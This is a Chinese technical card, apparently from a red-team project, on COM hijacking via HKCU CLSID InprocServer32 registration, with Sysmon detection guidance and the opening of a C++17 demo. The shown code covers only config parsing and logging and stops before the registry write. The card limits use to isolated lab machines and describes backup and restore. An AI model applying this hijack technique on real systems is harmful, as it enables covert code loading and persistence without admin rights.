# COM 劫持加载（R-C2X-46）

语言/运行时：C++17（MSVC 19.3x，x64；PowerShell 5.1/7.4+ 可替代注册表写入） ｜ 平台与架构：Windows 10 22H2 / Windows 11 x64 ｜ 依赖与版本：Windows SDK 10.0.22621、`ole32.lib`、`advapi32.lib`；MSVC 19.3x（具体版本以 `cl` 输出为准） ｜ 前提与权限：已授权隔离测试机；HKCU 写入无需管理员；自备代理 DLL 与触发客户端位数一致；Sysmon 7/12/13 已按实验配置启用 ｜ 动作：写 `HKCU\Software\Classes\CLSID\{<CLSID>}\InprocServer32`（默认值为 `<DLL_PATH>`、`ThreadingModel`），由 `CoCreateInstance` 触发进程内加载，随后恢复或删除自建键 ｜ 占位符：`<CLSID>`、`<DLL_PATH>`、`<THREADING_MODEL>`（另沿用 D02 通用 `<CONFIG_FILE>`、`<LOG_FILE>`） ｜ 证据状态：文档核对

## 用途与边界

本卡给出一个最小可编译的 C++17 注册表操作与 COM 激活演示程序，说明 `HKCU\Software\Classes\CLSID` 下的进程内服务器注册如何被 `CoCreateInstance` 解析，并演示备份、写入、触发、恢复的完整闭环。宿主与代理 DLL 按 [D07 宿主清单与触发点](宿主清单与触发点.md) 第 2.1 节归为「自建 Demo 宿主」，对应第 3.2 节示例 B-1 与第 4 节「COM」类别中的首行；配置注入与日志字段沿用 [公共约定（R-C2X-D02）](../../../../../项目文档/代码卡组装/公共约定.md)。

边界条件：
- 只使用**自备 CLSID**（用 `CoCreateGuid` 或 `uuidgen` 自行生成并登记归属），或已停产、明确书面授权且当前无业务依赖的可写 CLSID；CLSID 由操作员在运行时注入，源码不内置任何真实组件标识。D07 第 3.2 节示例 B-1 的测试 CLSID 仅作该文示例专用，不代表任何真实组件，本卡不复制其字面值。
- 禁止覆盖真实在用的系统或第三方 COM 组件注册。写入前必须导出目标 CLSID 键的 `.reg` 备份，程序退出时恢复原有键值或删除本次新建的键；异常路径由 RAII 回滚保证不留下半写入状态。
- 只为已授权隔离测试机的自建进程内 COM 服务器演示加载链。`DllGetClassObject` 返回的接口只做最小 `IUnknown` 实现，不执行真实载荷、不联网、不提权、不隐藏进程或日志。
- 不提交编译产物、代理 DLL 二进制、导出的 `.reg` 备份、私钥与运行日志；本卡证据状态为 `文档核对`，机制与事件号已对照 [D07 官方文档核对表](宿主清单与触发点.md)，注册表写入与 Sysmon 事件组合尚未在隔离机实测。

## 调用链关键约定与易错点

### HKCU 类注册与 HKLM 的优先级

COM 解析 CLSID 时按「每用户类注册优先于机器级类注册」的顺序查找：`HKCU\Software\Classes\CLSID\{<CLSID>}` 先于 `HKLM\SOFTWARE\Classes\CLSID\{<CLSID>}`（两者最终都映射到 `HKEY_CLASSES_ROOT` 的合并视图，但 HKCU 优先级更高）。因此在同一 CLSID 下写 HKCU 的 `InprocServer32` 可以覆盖 HKLM 已有的进程内服务器路径，而无需管理员权限。

易错点：
- 合并视图不等于「同一份键」：`HKCU\Software\Classes\CLSID\{<CLSID>}\InprocServer32` 未设置的子值仍可能从 HKLM 继承；本卡因此同时显式写入默认值与 `ThreadingModel`，并在备份中记录这两个值原先是否存在，恢复时分别处理「恢复原值」与「删除本卡新增值」。
- 若目标 CLSID 原本在 HKLM 注册了 `LocalServer32`、`TreatAs` 或 `AppID`，HKCU 只覆盖 `InprocServer32` 可能出现解析结果混合的情况；这也是禁止覆盖真实在用组件的原因之一。本卡仅操作 `HKEY_CURRENT_USER`，不写 `HKLM`，不修改 `HKEY_CLASSES_ROOT` 本身。

### InprocServer32 默认值与 ThreadingModel

`InprocServer32` 的默认值是 DLL 路径（`REG_SZ`），通常写绝对路径；`ThreadingModel` 为 `REG_SZ`，取值决定 COM 在哪个套间加载并调用该 DLL：

| `ThreadingModel` | 含义 | 与客户端 `CoInitializeEx` 的配合 |
| --- | --- | --- |
| `Apartment` | 单线程套间（STA），对象只在创建它的 STA 线程上执行 | 客户端用 `COINIT_APARTMENTTHREADED` 时直接调用；客户端为 MTA 时 COM 在客户端进程内另建 STA 承载并跨套间封送 |
| `Free` | 多线程套间（MTA），对象可被 MTA 内任意线程调用 | 客户端用 `COINIT_MULTITHREADED` 时直接调用；STA 客户端需经代理 |
| `Both` | 同时支持 STA 与 MTA，在创建者所在套间直接加载 | 客户端 `COINIT_APARTMENTTHREADED` 或 `COINIT_MULTITHREADED` 均可 |
| `Neutral` | 中性套间（官方文档列出的取值，本卡触发矩阵不覆盖） | 本卡不接受该值，避免引入未核对的套间行为 |

`ThreadingModel` 省略时 COM 把 DLL 载入主 STA；自建进程内服务器应显式写入该值。D07 第 3.2 节示例 B-1 与 Shell 扩展场景使用 `Apartment`，本卡默认 `<THREADING_MODEL>` 为 `Apartment` 并据此选择 `COINIT_APARTMENTTHREADED`；若操作员改为 `Free`，程序改用 `COINIT_MULTITHREADED`。若调用线程已用另一种模式初始化 COM，`CoInitializeEx` 返回 `RPC_E_CHANGED_MODE`（`0x80010106`），属套间不匹配而非注册表失败，本卡按校验失败（退出码 3）处理。

### LocalServer32 与 InprocServer32 的差别

- `InprocServer32` 对应 `CLSCTX_INPROC_SERVER`：COM 在**客户端进程内** `LoadLibraryW` 指定 DLL，随后调用 `GetProcAddress(h, "DllGetClassObject")`。Sysmon 7 的 `Image` 是客户端进程，`ImageLoaded` 是该 DLL。
- `LocalServer32` 对应 `CLSCTX_LOCAL_SERVER`：注册值是 EXE 路径，COM 启动独立本地服务器进程（常见激活参数含 `-Embedding`），再由该 EXE 自行决定加载哪个 DLL。Sysmon 1 记录新进程及其 `ParentImage`，Sysmon 7 的 `Image` 是本地服务器进程。D07 第 4 节「COM / LocalServer32 本地服务器」行给出该变体的观测要点，本卡只实现 `InprocServer32` 路径。
- 两者可以注册在同一自建 CLSID 下，但不要在同一测试里混用 `CLSCTX_INPROC_SERVER` 与 `CLSCTX_LOCAL_SERVER` 却只写其中一个子键，否则得到 `REGDB_E_CLASSNOTREG`（`0x80040154`）或 `0x80080005`（`CO_E_SERVER_EXEC_FAILURE`）。

### 64 位进程与 WOW6432Node 视图差异

在 64 位 Windows 上，32 位与 64 位进程看到的注册表视图不同：
- 64 位客户端读写 `HKCU\Software\Classes\CLSID\{<CLSID>}` 的 64 位视图；32 位客户端在同一路径下被重定向到 `HKCU\Software\Classes\WOW6432Node\CLSID\{<CLSID>}`（读取 HKLM 时同样有 `WOW6432Node` 分流）。
- `InprocServer32` 指向的 DLL 位数必须与激活它的进程一致：64 位客户端加载 32 位 DLL 时 `LoadLibraryW` 失败（`ERROR_BAD_EXE_FORMAT=193`），COM 通常映射为 `0x800700C1` 一类 `HRESULT_FROM_WIN32` 错误。
- 本卡源码为 x64，使用默认视图读写 HKCU；测试客户端与自建代理 DLL 统一 x64，若做 32 位对照须同时使用 32 位客户端、32 位 DLL 与 `WOW6432Node` 视图，不要把两套结果混判。用 `reg query` 核对时，从 64 位 `cmd.exe` 查 32 位注册需加 `/reg:32`，否则会报「找不到指定的键/值」而误判为未注册。

### DllGetClassObject 与类工厂要求

`CoCreateInstance` 的完整链路是：读 CLSID 注册 → `LoadLibraryW(<DLL_PATH>)` → `GetProcAddress("DllGetClassObject")` → 调用 `DllGetClassObject(REFCLSID, REFIID_IID_IClassFactory, &ppv)` → `IClassFactory::CreateInstance` → `QueryInterface` 取目标接口。

易错点：
- 代理 DLL 必须**导出 `DllGetClassObject`**，且该函数对目标 CLSID 返回实现了 `IClassFactory` 的对象；只写 `DllMain` 或只导出普通函数不足以让激活成功。缺少该导出时 DLL 已被加载（Sysmon 7 可见），但 `CoCreateInstance` 返回 `CLASS_E_CLASSNOTAVAILABLE`（`0x80040111`）。这是「触发加载但激活失败」的典型分支，不能把 `CoCreateInstance` 失败等同于 DLL 未加载。
- `IClassFactory::CreateInstance` 必须返回实现 `IUnknown`（及客户端请求的接口）的对象；若 `QueryInterface` 不支持 `IID_IUnknown`，返回 `E_NOINTERFACE`（`0x80004002`）。`CoCreateInstance` 传入 `pUnkOuter=nullptr`，因此类工厂不需要支持聚合，不接受聚合时返回 `CLASS_E_NOAGGREGATION`（`0x80040110`）。`DllMain(DLL_PROCESS_ATTACH)` 持有加载器锁，只做保存句柄、路径与计数，禁止在其中调用 `LoadLibraryW`、COM、`CreateThread` 或 CRT 文件 I/O（见 [D07 第 3.1 节](宿主清单与触发点.md) 与 R-C2X-43 的加载器锁说明）；用 `dumpbin /exports <DLL_PATH>` 核对 `DllGetClassObject`、`DllCanUnloadNow` 是否存在。

### 注册表写入与清理接口

- C++ 侧：`RegCreateKeyExW`（建/开 `HKCU\Software\Classes\CLSID\{<CLSID>}\InprocServer32`）、`RegSetValueExW`（写默认值与 `ThreadingModel`，`REG_SZ` 字节数含结尾 NUL）、`RegQueryValueExW`（备份原值，`lpValueName=nullptr` 读默认值）、`RegDeleteValueW`（清除本卡新增值）、`RegDeleteTreeW`（删除本卡新建的 `InprocServer32` 子键）、`RegDeleteKeyW`（删除已空的 CLSID 键）。所有调用传 `HKEY_CURRENT_USER`，不提权、不写 HKLM。
- PowerShell 5.1/7.4+ 侧可用 `Registry` 提供程序做等价操作：`Get-ItemProperty`/`New-ItemProperty` 备份与写入，`Remove-ItemProperty`/`Remove-Item` 清理，`reg export` 导出完整子树备份。命令行操作只作为人工核对与回滚手段，主代码单元使用 Win32 API。无论哪条路径，写入前先 `reg export "HKCU\Software\Classes\CLSID\{<CLSID>}" <备份.reg>`；程序内再对每个被覆盖的值做内存备份并由 RAII 对象在退出或异常时恢复，两层备份互不替代。

### Sysmon 12/13 与 Sysmon 7 的关联判读

注册表写入与模块加载属于不同事件通道，必须按时间窗与 `ProcessGuid`/`ProcessId` 关联：
1. 先查 Sysmon 13（`EventType=SetValue`）与 Sysmon 12（`EventType=CreateKey`/`DeleteKey`），确认 `TargetObject` 含 `HKCU\Software\Classes\CLSID\{<CLSID>}\InprocServer32`、`Details` 为 `<DLL_PATH>` 或 `ThreadingModel`，`Image` 为本卡宿主进程；清理恢复阶段会再产生一组 12/13 事件，需与写入阶段区分时间顺序。
2. 再查同一 `ProcessGuid` 的 Sysmon 7（`Image`=客户端进程、`ImageLoaded`=`<DLL_PATH>`），确认加载确实发生在 `CoCreateInstance` 调用期间；Sysmon 7 默认关闭，必须显式启用 `ImageLoad` 并按宿主进程名过滤（见 [D07 第 5.1 节](宿主清单与触发点.md)）。
3. 不要只看单条事件：一次自检（`--selftest`）不产生 12/13 与 7；「13 写入 + 7 加载」同时出现才支持本卡链路；只有 13 无 7 时排查 CLSID 视图、位数、DLL 路径与激活上下文；只有 7 无 13 时排查是否存在其他加载路径或其他进程的写入。

## 配置占位符与日志表

### 配置注入与优先级
按 [公共约定（R-C2X-D02）](../../../../../项目文档/代码卡组装/公共约定.md) 第 2.1、3.2、6.1 节，四层优先级由高到低为：命令行参数 > 环境变量 `CSKF_<NAME>` > JSON 配置文件字段 `<name>` > 编译期默认宏 `CSKF_<NAME>_DEFAULT`。`<CLSID>`、`<THREADING_MODEL>` 为本卡扩展占位符，沿用同一合并规则；`<DLL_PATH>`、`<CONFIG_FILE>`、`<LOG_FILE>` 沿用 D02 第 2.4 节定义。默认日志输出到 `stderr`，可用 `2> <LOG_FILE>` 重定向到 `<LOG_FILE>`，程序不主动写日志文件。

| 占位符/选项 | 类型 | 默认值 | 取值范围与格式 | JSON 字段 | 环境变量 | 编译期宏 |
| --- | --- | --- | --- | --- | --- | --- |
| `<CLSID>` | string | 无（须注入） | `{XXXXXXXX-XXXX-XXXX-XXXX-XXXXXXXXXXXX}`，8-4-4-4-12 位十六进制，大小写不敏感；自备或已停产且明确授权的可写 CLSID | `clsid` | `CSKF_CLSID` | `CSKF_CLSID_DEFAULT`（宽字符串宏，默认空） |
| `<DLL_PATH>` | path | 无（须注入） | 绝对路径，长度 ≤260，不含 `..`、`"`、通配符与控制字符；自建 x64 DLL，位数与客户端一致 | `dll_path` | `CSKF_DLL_PATH` | `CSKF_DLL_PATH_DEFAULT`（宽字符串宏，默认空） |
| `<THREADING_MODEL>` | enum | `Apartment` | `Apartment`、`Free`、`Both`（不接受 `Neutral` 或空串） | `threading_model` | `CSKF_THREADING_MODEL` | `CSKF_THREADING_MODEL_DEFAULT`（宽字符串宏） |
| `<CONFIG_FILE>` | path | `./cskf.json` | UTF-8 无 BOM JSON 对象，≤1 MiB；显式 `--config` 指定但不存在或不可读按 `E_ARG` 退出 | —（入口） | `CSKF_CONFIG` | `CSKF_CONFIG_DEFAULT` |
| `--selftest` | 开关 | 关 | 只校验 CLSID 格式、`<DLL_PATH>` 语法与存在性、`<THREADING_MODEL>` 取值；不打开注册表写键、不调用 COM | — | — | — |

JSON 示例（合法 JSON，不含真实地址与凭据；未知字段忽略并在 `WARN` 记一次，不打印字段值）：

```json
{
  "clsid": "<CLSID>",
  "dll_path": "<DLL_PATH>",
  "threading_model": "Apartment"
}
```
条件：仅作字段与格式示例，不含真实 CLSID、路径、地址与凭据；实际使用时按四层优先级注入自建隔离靶场的值，用完删除，不提交入库。
检测/噪声：读取配置文件本身不产生系统遥测；未知字段只在 `config.warn` 记一次计数，不打印字段名与字段值。

### 退出码与错误短码
严格对齐 D02 第 5.1 节（0–4）：

| 退出码 | 短码 | 本卡触发条件 |
| --- | --- | --- |
| 0 | `E_OK` | `--selftest` 校验通过；或注册、`CoCreateInstance` 成功且恢复/删除键并复验通过 |
| 1 | `E_ARG` / `E_NOT_FOUND` | 未知参数或缺值；显式 `--config` 路径不存在；`<CLSID>` 格式非法；`<DLL_PATH>` 语法非法或文件不存在；`<THREADING_MODEL>` 越界 |
| 2 | `E_NET` | 本卡无网络操作，不使用该分类 |
| 3 | `E_VERIFY` / `E_JSON` | JSON 语法错误、UTF-8 BOM、非 UTF-8、重复键、顶层非对象、字段类型不符；`CoInitializeEx` 返回 `RPC_E_CHANGED_MODE`；`CoCreateInstance` 返回失败 HRESULT（含 `0x80040111`、`0x80004002`、`0x800700C1`）；恢复后复验不一致 |
| 4 | `E_PERM` | `RegCreateKeyExW`/`RegSetValueExW`/`RegDeleteTreeW`/`RegDeleteValueW` 返回 `ERROR_ACCESS_DENIED`(5) 或 `ERROR_PRIVILEGE_NOT_HELD`(1314)；读取配置或 DLL 属性访问被拒 |

### stderr JSON Lines 字段
每行一个完整 JSON 对象，UTF-8 无 BOM，行尾 `\n`，单条 ≤4 KiB；固定字段每行必出，可选字段不适用时省略，不写 `null`。固定字段与可选字段定义见 D02 第 4.1 节；本卡声明 5 个扩展字段：`clsid`、`dll_path`、`threading_model`、`reg_path`、`hresult`（均为占位符或本地自建路径，不含真实主机、用户名、凭据与密钥；日志不提交入库）。

| 字段 | 类型 | 约束与含义 |
| --- | --- | --- |
| `ts` | string | RFC 3339 UTC 毫秒时间戳，形如 `2026-12-22T08:00:00.123Z`，带 `Z` |
| `level` | string | `DEBUG`、`INFO`、`WARN`、`ERROR` |
| `component` | string | 固定 `com_hijack` |
| `event` | string | 小写点分：`config.load`、`config.warn`、`selftest.config`、`selftest.path`、`reg.backup`、`reg.write`、`com.activate`、`reg.restore`、`reg.restore.verify`、`run.done` |
| `session_id` | string | 本卡无会话上下文，固定 `""` |
| `task_id` | string | 本卡无任务上下文，固定 `""` |
| `rc` | integer | 本条事件结果码，0–4，与本卡退出码分类一致 |
| `msg` | string | 单行中文或英文短句，不含换行，≤256 字符 |
| `err` | string | 可选；错误短码加简短原因，如 `E_VERIFY: CoCreateInstance failed hr=0x80040111 (CLASS_E_CLASSNOTAVAILABLE)` |
| `bytes` | integer | 可选；本卡无载荷读写，`reg.write` 记写入的注册表字符串字节数，其余事件固定 `0` |
| `clsid` | string | 扩展；合并后的 `<CLSID>` 字面值（自备测试标识，非真实组件） |
| `dll_path` | string | 扩展；合并后的 `<DLL_PATH>` |
| `threading_model` | string | 扩展；合并后的 `<THREADING_MODEL>` |
| `reg_path` | string | 扩展；固定形式 `HKCU\Software\Classes\CLSID\{<CLSID>}\InprocServer32` |
| `hresult` | string | 可选；`CoCreateInstance` 或 `CoInitializeEx` 的 HRESULT，形如 `0x80040111` |

## 代码单元

以下为可直接用 MSVC x64 编译的单文件 C++17 源码，含四层配置合并、`--selftest` 只读校验、原值备份、`InprocServer32` 写入、`CoCreateInstance` 触发、恢复/删除与异常回滚。

```cpp
// =============================================================================
// 文件：cskf_com_hijack.cpp（编译产物 <HOST_EXE>）
// 用途：仅用于已授权隔离测试机的 HKCU CLSID InprocServer32 注册、COM 激活与回滚演示。
// 输入：<CLSID>、<DLL_PATH>、<THREADING_MODEL>（命令行 > CSKF_* > JSON > 编译宏）。
// 输出：stderr 上的 JSON Lines（D02 第 4.1 节固定字段 + 本卡 5 个扩展字段）。
// 依赖：Windows SDK 10.0.22621、MSVC 19.3x、ole32.lib、advapi32.lib；无第三方库。
// 约束：不写真实地址/凭据/密钥；不写 HKLM；不覆盖真实在用 COM 组件；不提交二进制。
// 事故边界：写入前由调用方 reg export 备份整个 CLSID 键；本程序另对每个被覆盖的值做
//           内存备份，并用 RAII 在退出、异常或激活失败时恢复或删除本次改动。
// =============================================================================
#include <windows.h>
#include <objbase.h>
#include <cctype>
#include <cstdint>
#include <cstdio>
#include <cstdlib>
#include <cstring>
#include <cwctype>
#include <fstream>
#include <iterator>
#include <map>
#include <string>
#include <vector>
#pragma comment(lib, "ole32.lib")     // CoInitializeEx / CoCreateInstance / CLSIDFromString
#pragma comment(lib, "advapi32.lib")  // RegCreateKeyExW / RegSetValueExW / RegDeleteTreeW
// 编译期默认宏（D02 第 2.1、6.1 节最低优先级）。
// <CLSID> 与 <DLL_PATH> 默认为空，强制运行时注入，避免把任何具体组件标识或路径编进源码。
#ifndef CSKF_CLSID_DEFAULT
#define CSKF_CLSID_DEFAULT L""
#endif
#ifndef CSKF_DLL_PATH_DEFAULT
#define CSKF_DLL_PATH_DEFAULT L""
#endif
#ifndef CSKF_THREADING_MODEL_DEFAULT
#define CSKF_THREADING_MODEL_DEFAULT L"Apartment"
#endif
#ifndef CSKF_CONFIG_DEFAULT
#define CSKF_CONFIG_DEFAULT L"./cskf.json"
#endif
namespace {
// 编码与日志工具：CP_UTF8 + 0 不替换非法字节，非法 UTF-8 已在 JSON 解析阶段拒绝。
std::wstring Utf8ToWide(const std::string& s) {
    if (s.empty()) return {};
    int n = MultiByteToWideChar(CP_UTF8, 0, s.data(), static_cast<int>(s.size()), nullptr, 0);
    if (n <= 0) return {};
    std::wstring w(static_cast<size_t>(n), L'\0');
    MultiByteToWideChar(CP_UTF8, 0, s.data(), static_cast<int>(s.size()), &w[0], n);
    return w;
}
std::string WideToUtf8(const std::wstring& w) {
    if (w.empty()) return {};
    int n = WideCharToMultiByte(CP_UTF8, 0, w.data(), static_cast<int>(w.size()), nullptr, 0, nullptr, nullptr);
    if (n <= 0) return {};
    std::string s(static_cast<size_t>(n), '\0');
    WideCharToMultiByte(CP_UTF8, 0, w.data(), static_cast<int>(w.size()), &s[0], n, nullptr, nullptr);
    return s;
}
// JSON 字符串转义：控制字符写成 \u00XX，反斜杠与双引号转义，UTF-8 字节原样透传。
std::string EscapeJson(const std::string& s) {
    static const char kHex[] = "0123456789abcdef";
    std::string out; out.reserve(s.size() + 8);
    for (unsigned char c : s) {
        if (c == '"' || c == '\\') { out.push_back('\\'); out.push_back(static_cast<char>(c)); }
        else if (c == '\n') out += "\\n";
        else if (c == '\r') out += "\\r";
        else if (c == '\t') out += "\\t";
        else if (c < 0x20) { out += "\\u00"; out.push_back(kHex[(c >> 4) & 0xF]); out.push_back(kHex[c & 0xF]); }
        else out.push_back(static_cast<char>(c));
    }
    return out;
}
std::string UtcNowIso8601() {  // GetSystemTimePreciseAsFileTime 需 Windows 8+，本卡基线为 Windows 10/11
    FILETIME ft{}; GetSystemTimePreciseAsFileTime(&ft);
    SYSTEMTIME st{}; FileTimeToSystemTime(&ft, &st);
    char buf[32];
    std::snprintf(buf, sizeof(buf), "%04u-%02u-%02uT%02u:%02u:%02u.%03uZ",
                  st.wYear, st.wMonth, st.wDay, st.wHour, st.wMinute, st.wSecond, st.wMilliseconds);
    return std::string(buf);
}
// 本卡扩展字段集合；不适用的字段不序列化，避免写入 null 占位。
struct LogFields {
    const char* err = nullptr;
    const wchar_t* clsid = nullptr;
    const wchar_t* dll_path = nullptr;
    const wchar_t* threading_model = nullptr;
    const wchar_t* reg_path = nullptr;
    const char* hresult = nullptr;
    int bytes = -1;
};
void Emit(const char* level, const char* event, int rc, const std::string& msg,
          const LogFields& f = {}) {
    std::string line = "{\"ts\":\"" + UtcNowIso8601() + "\",\"level\":\"" + level +
        "\",\"component\":\"com_hijack\",\"event\":\"" + event +
        "\",\"session_id\":\"\",\"task_id\":\"\",\"rc\":" + std::to_string(rc) +
        ",\"msg\":\"" + EscapeJson(msg) + "\"";
    if (f.err && *f.err) line += ",\"err\":\"" + EscapeJson(f.err) + "\"";
    if (f.clsid) line += ",\"clsid\":\"" + EscapeJson(WideToUtf8(f.clsid)) + "\"";
    if (f.dll_path) line += ",\"dll_path\":\"" + EscapeJson(WideToUtf8(f.dll_path)) + "\"";
    if (f.threading_model) line += ",\"threading_model\":\"" + EscapeJson(WideToUtf8(f.threading_model)) + "\"";
    if (f.reg_path) line += ",\"reg_path\":\"" + EscapeJson(WideToUtf8(f.reg_path)) + "\"";
    if (f.hresult && *f.hresult) line += ",\"hresult\":\"" + EscapeJson(f.hresult) + "\"";
    if (f.bytes >= 0) line += ",\"bytes\":" + std::to_string(f.bytes);
    line += "}\n";
    // 单条日志 ≤4 KiB（D02 第 4.1 节）；msg 与 err 已在调用处受控，仍做上限截断。
    if (line.size() > 4096) line = line.substr(0, 4092) + "...}\n";
    std::fwrite(line.data(), 1, line.size(), stderr);
    std::fflush(stderr);
}
std::string HrToString(HRESULT hr) {
    char buf[16];
    std::snprintf(buf, sizeof(buf), "0x%08lX", static_cast<unsigned long>(hr));
    return std::string(buf);
}
const char* DescribeHresult(HRESULT hr) {
    switch (hr) {
    case S_OK: return "S_OK";
    case REGDB_E_CLASSNOTREG: return "REGDB_E_CLASSNOTREG (CLSID 未注册或注册视图/位数不匹配)";
    case CLASS_E_CLASSNOTAVAILABLE: return "CLASS_E_CLASSNOTAVAILABLE (DLL 已加载但缺少 DllGetClassObject 或类不可用)";
    case CLASS_E_NOAGGREGATION: return "CLASS_E_NOAGGREGATION (类工厂不支持聚合)";
    case E_NOINTERFACE: return "E_NOINTERFACE (类工厂未返回请求接口)";
    case RPC_E_CHANGED_MODE: return "RPC_E_CHANGED_MODE (COM 套间模式与线程已初始化模式冲突)";
    case E_ACCESSDENIED: return "E_ACCESSDENIED (访问被拒)";
    case E_OUTOFMEMORY: return "E_OUTOFMEMORY (内存不足)";
    default: return "未列出的 HRESULT，按十六进制值对照 Win32/COM 错误码";
    }
}
// 最小 JSON 对象解析（仅接受扁平字符串字段，拒绝 BOM、非 UTF-8、重复键与尾随逗号）
bool ValidUtf8(const std::string& s) {
    size_t i = 0;
    while (i < s.size()) {
        unsigned char c = static_cast<unsigned char>(s[i]);
        if (c < 0x80) { ++i; continue; }
        size_t need = 0; uint32_t cp = 0;
        if ((c & 0xE0) == 0xC0) { need = 1; cp = c & 0x1F; }
        else if ((c & 0xF0) == 0xE0) { need = 2; cp = c & 0x0F; }
        else if ((c & 0xF8) == 0xF0) { need = 3; cp = c & 0x07; }
        else return false;
        if (i + need >= s.size()) return false;
        for (size_t k = 1; k <= need; ++k) {
            unsigned char c2 = static_cast<unsigned char>(s[i + k]);
            if ((c2 & 0xC0) != 0x80) return false;
            cp = (cp << 6) | (c2 & 0x3F);
        }
        // 拒绝过短编码、超范围码点与 UTF-16 代理码点。
        if ((need == 1 && cp < 0x80) || (need == 2 && cp < 0x800) ||
            (need == 3 && cp < 0x10000) || cp > 0x10FFFF || (cp >= 0xD800 && cp <= 0xDFFF)) return false;
        i += need + 1;
    }
    return true;
}
void AppendUtf8(std::string& out, uint32_t cp) {
    if (cp < 0x80) out.push_back(static_cast<char>(cp));
    else if (cp < 0x800) { out += static_cast<char>(0xC0 | (cp >> 6)); out += static_cast<char>(0x80 | (cp & 0x3F)); }
    else if (cp < 0x10000) { out += static_cast<char>(0xE0 | (cp >> 12)); out += static_cast<char>(0x80 | ((cp >> 6) & 0x3F)); out += static_cast<char>(0x80 | (cp & 0x3F)); }
    else { out += static_cast<char>(0xF0 | (cp >> 18)); out += static_cast<char>(0x80 | ((cp >> 12) & 0x3F)); out += static_cast<char>(0x80 | ((cp >> 6) & 0x3F)); out += static_cast<char>(0x80 | (cp & 0x3F)); }
}
void SkipWs(const std::string& s, size_t& p) {
    while (p < s.size() && (s[p] == ' ' || s[p] == '\t' || s[p] == '\r' || s[p] == '\n')) ++p;
}
bool ParseHex4(const std::string& s, size_t& p, uint32_t& out) {
    if (p + 4 > s.size()) return false;
    out = 0;
    for (int i = 0; i < 4; ++i) {
        unsigned char h = static_cast<unsigned char>(s[p++]);
        uint32_t d = (h >= '0' && h <= '9') ? h - '0' : (h >= 'a' && h <= 'f') ? h - 'a' + 10 :
                     (h >= 'A' && h <= 'F') ? h - 'A' + 10 : 0xFFFFFFFFu;
        if (d == 0xFFFFFFFFu) return false;
        out = (out << 4) | d;
    }
    return true;
}
bool ParseJsonString(const std::string& s, size_t& p, std::string& out) {
    if (p >= s.size() || s[p] != '"') return false;
    ++p; out.clear();
    while (p < s.size()) {
        unsigned char c = static_cast<unsigned char>(s[p]);
        if (c == '"') { ++p; return true; }
        if (c < 0x20) return false;  // JSON 规范：未转义控制字符非法
        if (c != '\\') { out.push_back(static_cast<char>(c)); ++p; continue; }
        ++p; if (p >= s.size()) return false;
        char e = s[p++];
        switch (e) {
        case '"': case '\\': case '/': out.push_back(e); break;
        case 'b': out.push_back('\b'); break;
        case 'f': out.push_back('\f'); break;
        case 'n': out.push_back('\n'); break;
        case 'r': out.push_back('\r'); break;
        case 't': out.push_back('\t'); break;
        case 'u': {
            uint32_t cp = 0;
            if (!ParseHex4(s, p, cp)) return false;
            if (cp >= 0xD800 && cp <= 0xDBFF) {  // 高代理必须紧跟低代理，合并为补充平面码点
                if (p + 6 > s.size() || s[p] != '\\' || s[p + 1] != 'u') return false;
                p += 2; uint32_t low = 0;
                if (!ParseHex4(s, p, low) || low < 0xDC00 || low > 0xDFFF) return false;
                cp = 0x10000 + ((cp - 0xD800) << 10) + (low - 0xDC00);
            } else if (cp >= 0xDC00 && cp <= 0xDFFF) return false;
            AppendUtf8(out, cp);
            break;
        }
        default: return false;
        }
    }
    return false;  // 字符串未闭合
}

// 返回 0 表示成功；否则返回 3 并写入 err（"E_JSON: ..." 或 "E_VERIFY: ..."）。
int ParseConfigJson(const std::string& text, std::map<std::string, std::string>& kv, std::string& err) {
    if (text.size() >= 3 && static_cast<unsigned char>(text[0]) == 0xEF &&
        static_cast<unsigned char>(text[1]) == 0xBB && static_cast<unsigned char>(text[2]) == 0xBF) {
        err = "E_JSON: UTF-8 BOM is not allowed"; return 3;
    }
    if (!ValidUtf8(text)) { err = "E_JSON: invalid UTF-8"; return 3; }
    size_t p = 0; SkipWs(text, p);
    if (p >= text.size() || text[p] != '{') { err = "E_JSON: top-level must be an object"; return 3; }
    ++p; SkipWs(text, p);
    if (p < text.size() && text[p] == '}') { ++p; SkipWs(text, p); return p == text.size() ? 0 : (err = "E_JSON: trailing data", 3); }
    for (;;) {
        SkipWs(text, p);
        std::string key;
        if (!ParseJsonString(text, p, key)) { err = "E_JSON: invalid object key"; return 3; }
        SkipWs(text, p);
        if (p >= text.size() || text[p] != ':') { err = "E_JSON: expected ':'"; return 3; }
        ++p; SkipWs(text, p);
        if (p >= text.size()) { err = "E_JSON: missing value"; return 3; }
        if (text[p] != '"') {
            // 非字符串字段：跳过一个字面量后按 D02 第 3.2 节归为字段类型不符（E_VERIFY）。
            size_t start = p;
            if (text.compare(p, 4, "true") == 0) p += 4;
            else if (text.compare(p, 5, "false") == 0) p += 5;
            else if (text.compare(p, 4, "null") == 0) p += 4;
            else {
                if (text[p] == '-') ++p;
                while (p < text.size() && (std::isdigit(static_cast<unsigned char>(text[p])) ||
                       text[p] == '.' || text[p] == 'e' || text[p] == 'E' || text[p] == '+' || text[p] == '-')) ++p;
            }
            if (p == start) { err = "E_JSON: invalid value"; return 3; }
            err = "E_VERIFY: config field must be a string: " + key; return 3;
        }
        std::string val;
        if (!ParseJsonString(text, p, val)) { err = "E_JSON: invalid string value"; return 3; }
        if (kv.find(key) != kv.end()) { err = "E_JSON: duplicate key: " + key; return 3; }
        kv[key] = val;
        SkipWs(text, p);
        if (p >= text.size()) { err = "E_JSON: unterminated object"; return 3; }
        if (text[p] == '}') { ++p; break; }
        if (text[p] != ',') { err = "E_JSON: expected ',' or '}'"; return 3; }
        ++p; SkipWs(text, p);
        if (p < text.size() && text[p] == '}') { err = "E_JSON: trailing comma"; return 3; }
    }
    SkipWs(text, p);
    if (p != text.size()) { err = "E_JSON: trailing data"; return 3; }
    return 0;
}

// ---------------------------------------------------------------------------
// 配置读取与校验
// ---------------------------------------------------------------------------
struct Config {
    std::wstring clsid;
    std::wstring dll_path;
    std::wstring threading_model;
    std::wstring config_path;
    bool selftest = false;
};

int LoadConfigFile(const std::wstring& path, bool explicit_path,
                   std::map<std::string, std::string>& kv, std::string& err) {
    std::ifstream f(path.c_str(), std::ios::binary);
    if (!f) {
        if (explicit_path) { err = "E_ARG: explicit --config file not found or unreadable"; return 1; }
        return 0;  // 默认路径不存在时跳过文件层，继续按后续层合并
    }
    std::string text((std::istreambuf_iterator<char>(f)), std::istreambuf_iterator<char>());
    if (text.size() > 1024 * 1024) { err = "E_JSON: config exceeds 1 MiB"; return 3; }
    return ParseConfigJson(text, kv, err);
}

// 四层合并：命令行 > 环境变量 > JSON 字段 > 编译期默认宏。
